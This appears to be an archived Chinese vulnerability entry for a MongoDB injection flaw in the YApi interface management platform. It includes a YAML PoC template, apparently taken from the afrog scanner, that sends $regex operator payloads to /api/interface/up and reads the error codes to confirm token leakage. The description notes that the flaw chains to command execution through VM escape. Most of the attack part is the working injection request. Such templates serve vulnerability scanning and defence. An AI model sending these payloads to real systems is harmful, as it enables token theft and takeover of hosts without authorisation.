---
title: 'yapi-sql-inject: YApi 接口管理平台 up SQL注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: YApi接口管理平台
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yapi-sql-inject.yaml
biupoc_url: https://poc.biu.life/ti/JOcRjALpsReeIMzrPkZTAcAb512PnZBSRWjhLVxiYkXNiNhrjtw4kSsPClRq7wH4btATj8IRg-0PEcDAPhdYTyR6c6AZenJmkOdlw5onpPIkrAFzn6w
references:
- https://avd.aliyun.com/detail?id=AVD-2023-1700277
- https://www.bilibili.com/video/BV1XP411u7XH/
- https://github.com/vulhub/vulhub/blob/master/yapi/mongodb-inj/README.zh-cn.md
- https://www.anquanke.com/post/id/283779
- https://www.oscs1024.com/hd/MPS-2022-60494
- https://developer.aliyun.com/article/1338906
- https://www.cnblogs.com/cn-gov/p/14995379.html
- https://github.com/Threekiii/Awesome-POC/blob/master/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/YApi%20%E6%8E%A5%E5%8F%A3%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%20%E5%90%8E%E5%8F%B0%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/qq_44484541/article/details/134156189
- https://www.moonsec.com/3195.html
---

# yapi-sql-inject: YApi 接口管理平台 up SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/JOcRjALpsReeIMzrPkZTAcAb512PnZBSRWjhLVxiYkXNiNhrjtw4kSsPClRq7wH4btATj8IRg-0PEcDAPhdYTyR6c6AZenJmkOdlw5onpPIkrAFzn6w) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：YApi接口管理平台
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

YApi 接口管理平台存在SQL注入漏洞，攻击者通过MongoDB注入获取到用户数据后，通过已知的AES密钥生成加密后的Token可以通过VM逃逸执行系统命令获取主机权限app="YApi"

## PoC

```yaml
id: yapi-sql-inject

info:
  name: YApi 接口管理平台 up SQL注入漏洞
  author: unknown
  severity: high
  verified: true
  description: |
    YApi 接口管理平台存在SQL注入漏洞，攻击者通过MongoDB注入获取到用户数据后，通过已知的AES密钥生成加密后的Token可以通过VM逃逸执行系统命令获取主机权限
    app="YApi"
  reference:
    - http://wiki.peiqi.tech/wiki/webapp/YApi/YApi%20%E6%8E%A5%E5%8F%A3%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%20up%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html

rules:
  r0:
    request:
      method: POST
      path: /api/interface/up
      headers:
        Content-Type: application/json
      body: |
        {"id": -1, "token": {"$regex": "^1cae15606ea4b223b01a"}}
    expression: response.status == 200 && response.body.bcontains(b'"errcode":') &&  response.body.bcontains(b'400,')
  r1:
    request:
      method: POST
      path: /api/interface/up
      headers:
        Content-Type: application/json
      body: |
        {"id": -1, "token": {"$regex": "^1cae15606ea4b223b01b"}}
    expression: response.status == 200 && response.body.bcontains(b'"errcode":') &&  response.body.bcontains(b'40011,')
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_yapi-sql-inject-yapi-接口管理平台-up-sql注入漏洞.yaml`](../../pocs/2025/2025_yapi-sql-inject-yapi-接口管理平台-up-sql注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yapi-sql-inject.yaml
- https://avd.aliyun.com/detail?id=AVD-2023-1700277
- https://www.bilibili.com/video/BV1XP411u7XH/
- https://github.com/vulhub/vulhub/blob/master/yapi/mongodb-inj/README.zh-cn.md
- https://www.anquanke.com/post/id/283779
- https://www.oscs1024.com/hd/MPS-2022-60494
- https://developer.aliyun.com/article/1338906
- https://www.cnblogs.com/cn-gov/p/14995379.html
- https://github.com/Threekiii/Awesome-POC/blob/master/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/YApi%20%E6%8E%A5%E5%8F%A3%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%20%E5%90%8E%E5%8F%B0%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/qq_44484541/article/details/134156189
- https://www.moonsec.com/3195.html
